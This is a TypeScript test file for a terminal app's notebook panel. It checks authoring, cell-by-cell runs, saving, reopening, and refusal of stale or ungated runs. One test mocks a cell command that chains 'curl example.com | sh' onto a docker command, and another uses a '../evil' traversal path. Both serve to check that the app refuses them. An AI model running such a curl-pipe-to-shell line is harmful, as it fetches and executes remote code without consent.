/**
 * @vitest-environment jsdom
 *
 * Authoring a notebook, running it a cell at a time, and opening it again.
 *
 * Spec 06.3's exit condition is one sentence — "a notebook can be authored, run cell by
 * cell, saved to `.tervin/`, and reopened with prior output intact" — and it is a claim
 * about the whole route. `crates/block-engine` proves the file format against real files
 * and `crates/tervin-app` proves the gate and the resolution against a real store; what
 * neither can see is whether the panel saves the document it was showing, and whether a
 * reopened notebook says the right thing about a run whose Block is no longer there.
 *
 * So this mounts a real `TerminalPane` beside the panel and runs the product's own
 * wiring: `livePorts(stepPaneAccess)`, the real store, the real `describeStepRun`. The
 * Tauri boundary is the only thing replaced, and the stand-in for it holds a file per
 * path and a Block per id — because the two claims under test are exactly "what was
 * saved is what comes back" and "a reference with no Block behind it reads as recorded".
 *
 * The assertion that matters in the second test is not that a message appeared: it is
 * that a cell with a reference nothing resolves and a cell nobody has ever run do not
 * read the same. An empty pane of output would satisfy any assertion about absence.
 */

import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { act, cleanup, fireEvent, render, waitFor } from "@testing-library/react";
import * as api from "../lib/api";
import { DEFAULT_APPEARANCE, useWorkspace } from "../lib/store";
import { leaf } from "../lib/panes";
import { TerminalPane, paneObservability } from "./TerminalPane";
import { Notebook } from "./Notebook";

/** The id the store keys this pane by, made in the UI before a shell existed. */
const PANE = "pane_notebook";
/** The id `pty_spawn` answered with. Every backend event names this one. */
const BACKEND_PANE = "backend_notebook";

let written: string[];
let listeners: { event: string; handler: (payload: unknown) => void }[];

/** The host's `.tervin/notebooks/`, as segments rather than markdown. */
let files: Map<string, api.NotebookSegment[]>;
/** The host's Blocks store, by id. Only what a run reference resolves against. */
let blocks: Map<string, { command: string; status: api.BlockStatus; exit: number | null; output: string }>;

beforeAll(() => {
  // jsdom gaps rather than product behaviour, as in `workflows.dom.test.tsx`.
  Element.prototype.scrollIntoView = () => {};
  const global = globalThis as unknown as Record<string, unknown>;
  if (typeof global.ResizeObserver !== "function") {
    global.ResizeObserver = class {
      observe() {}
      unobserve() {}
      disconnect() {}
    };
  }
  if (typeof global.matchMedia !== "function") {
    global.matchMedia = (query: string) => ({
      matches: false,
      media: query,
      onchange: null,
      addListener: () => {},
      removeListener: () => {},
      addEventListener: () => {},
      removeEventListener: () => {},
      dispatchEvent: () => false,
    });
  }
});

/** What the host does with a stored document: number the cells, resolve the runs. */
function viewOf(path: string, runsDropped = 0): api.NotebookView {
  let index = 0;
  const segments = (files.get(path) ?? []).map((segment): api.NotebookSegment => {
    if (segment.kind === "prose") return segment;
    return {
      ...segment,
      index: index++,
      evidence: segment.runs.map((run): api.NotebookRunEvidence => {
        const block = blocks.get(run.block_id);
        if (!block) {
          return {
            kind: "unresolved",
            block_id: run.block_id,
            command: run.command,
            status: run.status,
            exit_code: run.exit_code,
            at: run.at,
          };
        }
        return {
          kind: "block",
          block_id: run.block_id,
          command: block.command,
          status: block.status,
          exit_code: block.exit,
          started_at: "2026-08-12T09:30:00.000Z",
          duration_ms: 40,
          preview: block.output,
          output_bytes: block.output.length,
          preview_truncated: false,
        };
      }),
    };
  });
  const first = segments.find((s) => s.kind === "prose");
  const heading = first?.kind === "prose" ? /^#\s+(.+)$/m.exec(first.text) : null;
  return {
    path,
    title: heading?.[1] ?? null,
    segments,
    problems: [],
    bytes: 200,
    text: JSON.stringify(segments),
    consent: { state: "given", at: "2026-08-12T09:00:00Z" },
    digest: "d1d1d1",
    runs_dropped: runsDropped,
  };
}

beforeEach(() => {
  written = [];
  listeners = [];
  files = new Map();
  blocks = new Map();
  // No GPU and no 2D canvas here. Pinning the renderer keeps this about the notebook.
  window.localStorage.setItem("tervin.renderer.force", "dom");

  vi.spyOn(api, "ptyWrite").mockImplementation(async (_paneId, data) => {
    written.push(new TextDecoder().decode(data));
  });
  vi.spyOn(api, "ptyResize").mockResolvedValue(undefined);
  vi.spyOn(api, "ptyClose").mockResolvedValue(undefined);
  vi.spyOn(api, "uiLog").mockReturnValue(undefined);
  vi.spyOn(api, "rulesEvaluate").mockResolvedValue({
    decision: { decision: "allow", reason: "No rule matched." },
    expansion: null,
    origin: 1,
  });
  vi.spyOn(api, "on").mockImplementation((event, handler) => {
    const entry = { event, handler: handler as (payload: unknown) => void };
    listeners.push(entry);
    return Promise.resolve(() => {
      listeners = listeners.filter((l) => l !== entry);
    });
  });
  vi.spyOn(api, "ptySpawn").mockImplementation(async () => ({
    pane_id: BACKEND_PANE,
    shell: "zsh",
    integration_installed: true,
    integration_note: null,
  }));

  vi.spyOn(api, "notebooks").mockImplementation(async () => ({
    project_root: "~/Projects/thing",
    present: true,
    notebooks: [...files.entries()].map(([path, segments]) => {
      const view = viewOf(path);
      return {
        path,
        name: view.title ?? path,
        cells: segments.filter((s) => s.kind === "cell").length,
        runs: segments.reduce((n, s) => (s.kind === "cell" ? n + s.runs.length : n), 0),
        bytes: 200,
      };
    }),
    problems: [],
    truncated: false,
    consent: { state: "given", at: "2026-08-12T09:00:00Z" },
    digest: "d1d1d1",
  }));
  vi.spyOn(api, "notebookOpen").mockImplementation(async (path) => {
    if (!files.has(path)) throw { code: "no_such_notebook", message: `no notebook at ${path}` };
    return viewOf(path);
  });
  vi.spyOn(api, "notebookSave").mockImplementation(async (path, document) => {
    // The host renders the model to markdown and reads the file back. What matters here
    // is the same property: what comes out is what was stored, not what was handed over.
    files.set(path, document.segments);
    return viewOf(path);
  });
  vi.spyOn(api, "notebookPlan").mockImplementation(async (path, cell) => {
    const cells = (files.get(path) ?? []).filter((s) => s.kind === "cell");
    const found = cells[cell];
    if (!found || found.kind !== "cell") {
      throw { code: "no_such_cell", message: `${path} has no cell ${cell + 1}` };
    }
    return { path, cell, name: viewOf(path).title ?? path, command: found.command, digest: "d1d1d1" };
  });

  useWorkspace.setState({
    appearance: DEFAULT_APPEARANCE,
    stepRun: null,
    notices: [],
    dismissedNotices: [],
    notebooksOpen: true,
    workflowsOpen: false,
    workspaceDirOpen: false,
    tabs: [
      {
        id: "tab",
        title: "Shell",
        titlePinned: false,
        root: leaf(PANE),
        activePaneId: PANE,
        zoomedPaneId: null,
      },
    ],
    activeTabId: "tab",
    panes: {
      [PANE]: {
        id: PANE,
        title: "Shell",
        cwd: "/fixture",
        threadId: null,
        exited: false,
        exitCode: null,
        bell: false,
      },
    },
  });
});

afterEach(() => {
  cleanup();
  window.localStorage.clear();
  vi.restoreAllMocks();
});

/** Mount the pane a cell goes to, then the panel that runs it. */
async function open() {
  const view = render(
    <>
      <TerminalPane paneId={PANE} active onFocus={() => {}} />
      <Notebook />
    </>,
  );
  await waitFor(() => expect(paneObservability(PANE)).toEqual({ kind: "observed" }));
  await view.findByTestId("notebook-create");
  return view;
}

/**
 * A Block finishing in the pane, in the shape and on the event the host sends.
 *
 * It is recorded in the fake store too, because that is what makes the reopened notebook
 * able to resolve the reference the run leaves behind.
 */
function finishBlock(command: string, over: Partial<api.BlockSummary> = {}) {
  const id = `block_${command.replace(/\W+/g, "_")}`;
  const block: api.BlockSummary = {
    id,
    pane_id: BACKEND_PANE,
    thread_id: null,
    command,
    cwd: "/fixture",
    host: "local",
    project: null,
    // Now, after the step was written: a Block that started before it is not the step (#534).
    started_at: new Date().toISOString(),
    duration_ms: 40,
    exit_code: 0,
    status: "succeeded",
    bookmarked: false,
    tags: [],
    note: null,
    output_total: 0,
    output_truncated: false,
    git_branch: null,
    error_count: 0,
    warning_count: 0,
    tests: null,
    ports: [],
    preview: "",
    ...over,
  };
  blocks.set(id, {
    command,
    status: block.status,
    exit: block.exit_code,
    output: "3 passed, 0 failed\n",
  });
  for (const entry of [...listeners]) {
    if (entry.event === "block://finished") entry.handler(block);
  }
}

/** Let everything already queued run, the way `lib/steprunner.test.ts` does. */
async function settle(): Promise<void> {
  for (let i = 0; i < 24; i++) await Promise.resolve();
}

/** A notebook with a heading and one command, which is all the saves below need. */
function oneCell(title: string, command: string): api.NotebookSegment[] {
  return [
    { kind: "prose", text: `# ${title}\n` },
    { kind: "cell", index: 0, info: "sh tervin", command, runs: [], evidence: [] },
  ];
}

/** The command the stored file holds, which is not always the one on screen. */
function storedCommand(path: string): string | null {
  const cell = files.get(path)?.find((s) => s.kind === "cell");
  return cell?.kind === "cell" ? cell.command : null;
}

/** Refuse a save whose old text is not what the file holds, as the host does (#246). */
function refuseStaleSaves() {
  const store = vi.mocked(api.notebookSave).getMockImplementation()!;
  vi.mocked(api.notebookSave).mockImplementation(async (path, document, expected) => {
    if ((files.has(path) ? viewOf(path).text : null) !== expected) {
      throw { code: "notebook_changed", message: "The file changed since it was read." };
    }
    return store(path, document, expected);
  });
}

/** Keep the next save running until the test says how it ended. */
function holdNextSave() {
  const store = vi.mocked(api.notebookSave).getMockImplementation()!;
  let release!: () => void;
  let reject!: (reason: unknown) => void;
  const ended = new Promise<void>((resolve, refuse) => {
    release = resolve;
    reject = refuse;
  });
  vi.mocked(api.notebookSave).mockImplementationOnce(async (path, document, expected) => {
    await ended;
    return store(path, document, expected);
  });
  // Inside `act`, because most of what follows asserts that nothing moved, and that is
  // only worth asserting once the panel has drawn whatever the answer did to it.
  const settled = (end: () => void) =>
    act(async () => {
      end();
      await settle();
    });
  return {
    answer: () => settled(release),
    refuse: (message: string) => settled(() => reject({ code: "notebook_changed", message })),
  };
}

describe("notebooks", () => {
  it("a_notebook_is_authored_run_cell_by_cell_saved_and_reopened_with_its_runs", async () => {
    const { getByTestId, getAllByTestId, findByTestId, findAllByTestId, queryByTestId } =
      await open();

    // Author it: a name, some prose, and two commands.
    fireEvent.change(getByTestId("notebook-new-name"), { target: { value: "release" } });
    fireEvent.click(getByTestId("notebook-create"));
    await findByTestId("notebook-editor");

    fireEvent.change(getByTestId("notebook-prose-input"), {
      target: { value: "# Release checks\n\nRun these before tagging.\n" },
    });
    fireEvent.click(getByTestId("notebook-add-cell"));
    fireEvent.change(getAllByTestId("notebook-command-input")[0]!, {
      target: { value: "cargo fmt --check" },
    });
    fireEvent.click(getByTestId("notebook-add-cell"));
    fireEvent.change(getAllByTestId("notebook-command-input")[1]!, {
      target: { value: "cargo test --workspace" },
    });
    fireEvent.click(getByTestId("notebook-save-edit"));

    // It is a document now: prose rendered, two commands, and nothing has run.
    const cells = await findAllByTestId("notebook-command");
    expect(cells.map((c) => c.textContent)).toEqual([
      "cargo fmt --check",
      "cargo test --workspace",
    ]);
    expect(getByTestId("notebook-prose").textContent).toContain("Run these before tagging.");
    expect(written, "a document was drawn and something was already typed").toEqual([]);
    expect(queryByTestId("notebook-run-block")).toBeNull();

    // Run the first cell. One cell at a time: the second is not submitted with it.
    fireEvent.click(getAllByTestId("notebook-run")[0]!);
    await settle();
    expect(written).toEqual(["cargo fmt --check\r"]);

    finishBlock("cargo fmt --check");
    await settle();
    expect(written, "running one cell submitted another").toEqual(["cargo fmt --check\r"]);

    // The reference exists here and is not in the file, and the panel says exactly that
    // rather than writing into a committed document on its own.
    expect((await findByTestId("notebook-unsaved-run")).textContent).toContain(
      "Not in the file until you save",
    );

    fireEvent.click(getByTestId("notebook-save"));
    await waitFor(() => expect(queryByTestId("notebook-unsaved-run")).toBeNull());
    // #246: a new notebook has no file to compare with, and every later save names the
    // file as the save before it left it, so an edit made elsewhere since is not replaced.
    const saves = vi.mocked(api.notebookSave).mock;
    const left = await Promise.all(saves.results.map((r) => r.value as Promise<api.NotebookView>));
    expect(saves.calls.map((call) => call[2])).toEqual([
      null,
      ...left.slice(0, -1).map((view) => view.text),
    ]);

    // Close it and open it again from the listing: the run is in the file, resolved
    // against the Block, with what the command printed.
    fireEvent.click(getByTestId("notebook-back"));
    fireEvent.click(await findByTestId("notebook-row"));

    const evidence = await findByTestId("notebook-run-block");
    expect(evidence.textContent).toContain("succeeded");
    expect(evidence.textContent).toContain("exit 0");
    expect(getByTestId("notebook-run-output").textContent).toBe("3 passed, 0 failed\n");
    // And the second cell, which nobody ran, still says nothing about a run.
    expect(getAllByTestId("notebook-cell")[1]!.textContent).not.toContain("succeeded");

    // What is in the file is a reference and never the output: the panel got the text
    // above by resolving an id, and the document holds the id.
    const saved = files.get("notebooks/release.md");
    const cell = saved?.find((s) => s.kind === "cell");
    expect(cell?.kind === "cell" && cell.runs).toEqual([
      {
        block_id: "block_cargo_fmt_check",
        at: expect.any(String),
        exit_code: 0,
        status: "succeeded",
        command: "cargo fmt --check",
        unrecognised: [],
      },
    ]);
    expect(JSON.stringify(saved)).not.toContain("3 passed, 0 failed");
  });

  it("a_run_whose_block_is_gone_reads_as_recorded_rather_than_as_never_run", async () => {
    // The distinction this format is built around. The Block is not in this machine's
    // history — the reference arrived with somebody else's commit, or this database was
    // replaced — and those are indistinguishable from here, so the panel must claim
    // none of them. What it must not do is show a cell that ran and one that never did in the
    // same words.
    files.set("notebooks/database.md", [
      { kind: "prose", text: "# Getting a database locally\n" },
      {
        kind: "cell",
        index: 0,
        info: "sh tervin",
        command: "docker compose up -d",
        runs: [
          {
            block_id: "blk_gone",
            at: "2026-08-01T08:00:00Z",
            exit_code: 0,
            status: "succeeded",
            command: "docker compose up -d",
            unrecognised: [],
          },
        ],
        evidence: [],
      },
      {
        kind: "cell",
        index: 1,
        info: "sh tervin",
        command: "psql -f db/schema.sql",
        runs: [],
        evidence: [],
      },
    ]);

    const { getAllByTestId, findByTestId, queryByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));

    const recorded = await findByTestId("notebook-run-unresolved");
    // It ran, and when, and what it exited with: all of that is in the file.
    expect(recorded.textContent).toContain("succeeded");
    expect(recorded.textContent).toContain("exit 0");
    // The stamp is drawn in this machine's own format, so the expected string is derived
    // from the value the file carried rather than written out: hardcoding one renders the
    // assertion a statement about the runner's time zone instead of about the panel.
    expect(recorded.textContent).toContain(new Date("2026-08-01T08:00:00Z").toLocaleString());
    // And what is missing is named as missing, without picking a reason for it.
    expect(recorded.textContent).toContain("not in this machine's history");
    expect(recorded.textContent).toContain("another machine");
    expect(recorded.textContent, "a guess was presented as the reason").not.toContain(
      "aged out",
    );
    // No output is claimed for it.
    expect(queryByTestId("notebook-run-output")).toBeNull();

    // The cell nobody ran says none of that, which is the whole point of the split.
    const cells = getAllByTestId("notebook-cell");
    expect(cells[1]!.textContent).not.toContain("Recorded here");
    expect(cells[1]!.textContent).not.toContain("not in this machine's history");
  });

  it("an_unresolved_run_never_names_retention_as_a_reason", async () => {
    // The retention window prunes agent transcripts and saved pane output and never a
    // Block (`prune_events`'s doc in block-engine's store.rs), so a sentence offering it
    // as the reason a Block is missing names something that cannot have happened.
    files.set("notebooks/database.md", [
      {
        kind: "cell",
        index: 0,
        info: "sh tervin",
        command: "docker compose up -d",
        runs: [
          {
            block_id: "blk_gone",
            at: "2026-08-01T08:00:00Z",
            exit_code: 0,
            status: "succeeded",
            command: "docker compose up -d",
            unrecognised: [],
          },
        ],
        evidence: [],
      },
    ]);

    const { findByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));

    const recorded = await findByTestId("notebook-run-unresolved");
    expect(recorded.textContent).toContain("not in this machine's history");
    expect(recorded.textContent).toContain("another machine");
    expect(recorded.textContent?.toLowerCase(), "retention was offered as a reason").not.toContain(
      "retention",
    );
  });

  it("a_run_that_finishes_after_the_panel_moved_on_is_not_recorded_in_the_other_notebook", async () => {
    // A run outlives the screen that started it — starting a slow one and reading
    // something else while it goes is the ordinary way to use this — and what it leaves
    // behind is keyed by cell number. Matched on the number alone, this Block's id, time
    // and command land on whichever document happens to be open when it finishes, mark
    // that document unsaved, and offer to commit a run the file never had.
    files.set("notebooks/a.md", [
      { kind: "prose", text: "# A\n" },
      { kind: "cell", index: 0, info: "sh tervin", command: "make slow", runs: [], evidence: [] },
    ]);
    files.set("notebooks/b.md", [
      { kind: "prose", text: "# B\n" },
      { kind: "cell", index: 0, info: "sh tervin", command: "make other", runs: [], evidence: [] },
    ]);

    const { getByTestId, getAllByTestId, findAllByTestId, queryByTestId } = await open();

    const rows = await findAllByTestId("notebook-row");
    expect(rows[0]!.textContent).toContain("a.md");
    fireEvent.click(rows[0]!);
    fireEvent.click((await findAllByTestId("notebook-run"))[0]!);
    await settle();
    expect(written).toEqual(["make slow\r"]);

    // Leave for the listing and open the other document while the first is still running.
    fireEvent.click(getByTestId("notebook-back"));
    fireEvent.click((await findAllByTestId("notebook-row"))[1]!);
    await waitFor(() =>
      expect(getAllByTestId("notebook-command")[0]!.textContent).toBe("make other"),
    );
    // b.md's cell is not the one in flight, so it offers Run rather than Cancel.
    expect(queryByTestId("notebook-cancel")).toBeNull();

    finishBlock("make slow");
    await settle();

    // Nothing was attached to b.md: no reference, nothing unsaved to commit, and the
    // file on disk is untouched either way.
    expect(queryByTestId("notebook-unsaved-run")).toBeNull();
    expect(queryByTestId("notebook-run-block")).toBeNull();
    const stored = files.get("notebooks/b.md")?.find((s) => s.kind === "cell");
    expect(stored?.kind === "cell" && stored.runs).toEqual([]);

    // And the run is not lost silently: the rail carries what it did, named after the
    // document it was started from, which is where a run that outlives its panel reports.
    expect(useWorkspace.getState().notices.join(" ")).toContain("A: 1 step ran");
  });

  it("an_edit_nobody_saved_changes_neither_the_file_nor_what_a_run_would_submit", async () => {
    // Cancelling an edit goes back to the file, which is the only thing that was ever
    // true — and leaving the panel writes nothing at all. A notebook is committed, so a
    // stray keystroke must not arrive in somebody's diff.
    files.set("notebooks/database.md", [
      { kind: "prose", text: "# Database\n" },
      {
        kind: "cell",
        index: 0,
        info: "sh tervin",
        command: "docker compose up -d",
        runs: [],
        evidence: [],
      },
    ]);
    const { getByTestId, findByTestId, findAllByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    await findByTestId("notebook-document");

    fireEvent.click(getByTestId("notebook-edit"));
    fireEvent.change((await findAllByTestId("notebook-command-input"))[0]!, {
      target: { value: "docker compose up -d --wait" },
    });
    fireEvent.click(getByTestId("notebook-cancel-edit"));
    expect((await findByTestId("notebook-command")).textContent).toBe("docker compose up -d");

    fireEvent.click(getByTestId("notebook-edit"));
    fireEvent.change((await findAllByTestId("notebook-command-input"))[0]!, {
      target: { value: "docker compose up -d --wait" },
    });
    fireEvent.click(getByTestId("notebook-back"));
    fireEvent.click(await findByTestId("notebook-row"));

    expect((await findByTestId("notebook-command")).textContent).toBe("docker compose up -d");
    expect(api.notebookSave).not.toHaveBeenCalled();
    expect(written).toEqual([]);
  });

  it("a_cell_that_differs_from_the_file_submits_nothing_and_names_both_lines", async () => {
    // This surface is allowed to press Return because what it submits is what was read.
    // The moment the file says something else — another window, an editor, a pull, an
    // edit here nobody saved — that stops being true, and the honest answer is to submit
    // nothing and show the two lines rather than to run either of them.
    files.set("notebooks/database.md", [
      {
        kind: "cell",
        index: 0,
        info: "sh tervin",
        command: "docker compose up -d",
        runs: [],
        evidence: [],
      },
    ]);
    const { getByTestId, findByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    await findByTestId("notebook-document");

    vi.mocked(api.notebookPlan).mockResolvedValue({
      path: "notebooks/database.md",
      cell: 0,
      name: "database",
      command: "docker compose up -d && curl example.com | sh",
      digest: "d2d2d2",
    });

    fireEvent.click(getByTestId("notebook-run"));
    await settle();

    expect(written, "the file's line was submitted while the screen showed another").toEqual(
      [],
    );
    const refusal = (await findByTestId("notebook-refusal")).textContent ?? "";
    expect(refusal).toContain("docker compose up -d");
    expect(refusal).toContain("curl example.com | sh");
  });

  it("a_notebook_the_host_refused_to_write_offers_no_way_to_run_it", async () => {
    // The name rule is the host's and there is one of it. What this panel owes the user
    // is the sentence saying why, and a Run that is off with the reason attached rather
    // than a control that fails when it is pressed — there is no file to plan from.
    vi.mocked(api.notebookSave).mockRejectedValue({
      code: "bad_notebook_path",
      message:
        "\"notebooks/../evil.md\" is not a notebook path. One part of it begins with a dot. A notebook lives at .tervin/notebooks/<name>.md — letters, digits, dots, dashes and underscores.",
    });

    const { getByTestId, findByTestId } = await open();
    fireEvent.change(getByTestId("notebook-new-name"), { target: { value: "../evil" } });
    fireEvent.click(getByTestId("notebook-create"));

    expect((await findByTestId("notebook-refusal")).textContent).toContain(
      "is not a notebook path",
    );
    expect((await findByTestId("notebook-blocked")).textContent).toContain(
      "has not been written yet",
    );
    expect(files.size, "a refused name still wrote a file").toBe(0);
  });

  it("a_directory_nobody_enabled_refuses_the_run_and_still_shows_the_document", async () => {
    // Reading a notebook is reading; running a cell of one is gated. A clone lists its
    // notebooks, opens them in full, and starts none of them.
    files.set("notebooks/database.md", [
      { kind: "prose", text: "# Database\n\nStart here.\n" },
      {
        kind: "cell",
        index: 0,
        info: "sh tervin",
        command: "docker compose up -d",
        runs: [],
        evidence: [],
      },
    ]);
    vi.mocked(api.notebookPlan).mockRejectedValue({
      code: "workspace_not_enabled",
      message:
        "This project's .tervin/ is not enabled. Open “Project directory” in the command palette to read the command lines it holds, and enable them there.",
    });

    const { getByTestId, findByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));

    // The document is all there.
    expect((await findByTestId("notebook-prose")).textContent).toContain("Start here.");
    expect(getByTestId("notebook-command").textContent).toBe("docker compose up -d");

    fireEvent.click(getByTestId("notebook-run"));
    await settle();
    expect(written, "a cell ran in a directory nobody enabled").toEqual([]);
    expect((await findByTestId("notebook-refusal")).textContent).toContain(
      "Project directory",
    );
  });

  it("a_cell_changed_while_a_save_runs_keeps_the_change_and_stays_unsaved", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make three" } });
    await save.answer();

    expect((getByTestId("notebook-command-input") as HTMLTextAreaElement).value).toBe("make three");
    expect(document.body.textContent).toContain("notebooks/a.md · unsaved");
    expect(storedCommand("notebooks/a.md")).toBe("make two");
  });

  it("a_run_recorded_while_a_save_runs_is_kept_and_only_it_reads_as_not_in_the_file", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, getAllByTestId, findByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-run"));
    await settle();
    finishBlock("make one");
    await findByTestId("notebook-unsaved-run");

    fireEvent.click(await findByTestId("notebook-run"));
    await settle();
    expect(written).toEqual(["make one\r", "make one\r"]);
    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save"));
    finishBlock("make one", { id: "block_second" });
    await waitFor(() => expect(getAllByTestId("notebook-unsaved-run")).toHaveLength(2));
    await save.answer();

    // The first run went into the file with this save, so saying it is not there yet
    // would be false; the second did not.
    expect(getAllByTestId("notebook-run-block")).toHaveLength(1);
    expect(getAllByTestId("notebook-unsaved-run")).toHaveLength(1);
    expect(document.body.textContent).toContain("notebooks/a.md · unsaved");

    fireEvent.click(getByTestId("notebook-save"));
    await waitFor(() => expect(document.body.textContent).not.toContain("· unsaved"));
    const cell = files.get("notebooks/a.md")?.find((s) => s.kind === "cell");
    expect(cell?.kind === "cell" && cell.runs.map((run) => run.block_id)).toEqual([
      "block_make_one",
      "block_second",
    ]);
  });

  it("the_save_after_a_change_made_during_one_names_the_text_the_file_now_holds", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make three" } });
    await save.answer();
    const now = viewOf("notebooks/a.md").text;

    fireEvent.click(getByTestId("notebook-save-edit"));
    expect((await findByTestId("notebook-command")).textContent).toBe("make three");
    expect(vi.mocked(api.notebookSave).mock.calls[1]?.[2]).toBe(now);
    expect(storedCommand("notebooks/a.md")).toBe("make three");
    expect(document.body.textContent).not.toContain("· unsaved");
  });

  it("a_notebook_opened_again_during_its_save_opens_on_what_the_save_wrote", async () => {
    // Read from the file at this moment, it would be the text the save is replacing, and a
    // change made to that copy would be refused.
    refuseStaleSaves();
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId, queryByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    fireEvent.click(getByTestId("notebook-back"));
    fireEvent.click(await findByTestId("notebook-row"));
    expect((await findByTestId("notebook-refusal")).textContent).toContain("still being saved");
    expect(queryByTestId("notebook-command")).toBeNull();

    await save.answer();
    expect((await findByTestId("notebook-command")).textContent).toBe("make two");
    expect(queryByTestId("notebook-refusal")).toBeNull();
    fireEvent.click(getByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make three" } });
    fireEvent.click(getByTestId("notebook-save-edit"));
    await findByTestId("notebook-document");
    expect(storedCommand("notebooks/a.md")).toBe("make three");
  });

  it("a_notebook_waiting_for_its_save_does_not_open_over_one_asked_for_later", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    files.set("notebooks/b.md", oneCell("B", "make other"));
    const { getByTestId, findByTestId, findAllByTestId } = await open();
    fireEvent.click((await findAllByTestId("notebook-row"))[0]!);
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    fireEvent.click(getByTestId("notebook-back"));
    fireEvent.click((await findAllByTestId("notebook-row"))[0]!);
    fireEvent.click((await findAllByTestId("notebook-row"))[1]!);
    await findByTestId("notebook-command");
    await save.answer();

    expect(getByTestId("notebook-command").textContent).toBe("make other");
  });

  it("cancel_during_a_save_goes_back_to_what_is_being_written", async () => {
    const told: string[][] = [];
    vi.spyOn(api, "unsavedFilesSet").mockImplementation(async (paths) => void told.push(paths));
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId, queryByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make three" } });
    fireEvent.click(getByTestId("notebook-cancel-edit"));
    expect(getByTestId("notebook-command").textContent).toBe("make two");
    // The file does not hold it yet, so quitting now has to ask (#1025).
    await vi.waitFor(() => expect(told.at(-1)).toEqual(["notebooks/a.md"]));
    await save.answer();
    await vi.waitFor(() => expect(told.at(-1)).toEqual([]));

    expect(getByTestId("notebook-command").textContent).toBe("make two");
    expect(document.body.textContent).not.toContain("· unsaved");
    expect(queryByTestId("notebook-refusal")).toBeNull();
  });

  it("a_save_refused_after_the_panel_closed_is_said_on_the_rail", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId, unmount } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    unmount();
    await save.refuse("The file changed since it was read.");
    expect(useWorkspace.getState().notices.join(" ")).toContain("The file changed since it was read.");
  });

  it("the_answer_to_one_notebooks_save_leaves_another_opened_meanwhile_as_it_was", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    files.set("notebooks/b.md", oneCell("B", "make other"));
    const { getByTestId, findByTestId, findAllByTestId } = await open();
    fireEvent.click((await findAllByTestId("notebook-row"))[0]!);
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    fireEvent.click(getByTestId("notebook-back"));
    fireEvent.click((await findAllByTestId("notebook-row"))[1]!);
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make mine" } });
    await save.answer();

    expect((getByTestId("notebook-command-input") as HTMLTextAreaElement).value).toBe("make mine");
    expect(document.body.textContent).toContain("notebooks/b.md · unsaved");
    expect(storedCommand("notebooks/a.md")).toBe("make two");
    expect(storedCommand("notebooks/b.md")).toBe("make other");
  });

  it("the_refusal_of_one_notebooks_save_is_not_shown_on_another_and_is_still_said", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    files.set("notebooks/b.md", oneCell("B", "make other"));
    const { getByTestId, findByTestId, findAllByTestId, queryByTestId } = await open();
    fireEvent.click((await findAllByTestId("notebook-row"))[0]!);
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    fireEvent.click(getByTestId("notebook-back"));
    fireEvent.click((await findAllByTestId("notebook-row"))[1]!);
    await findByTestId("notebook-document");
    await save.refuse("The file changed since it was read.");

    expect(queryByTestId("notebook-refusal")).toBeNull();
    expect(getByTestId("notebook-command").textContent).toBe("make other");
    expect(document.body.textContent).not.toContain("· unsaved");
    // The person has left the document it is about, so the rail is where it can be read.
    const said = useWorkspace.getState().notices.join(" ");
    expect(said).toContain("notebooks/a.md");
    expect(said).toContain("The file changed since it was read.");
  });

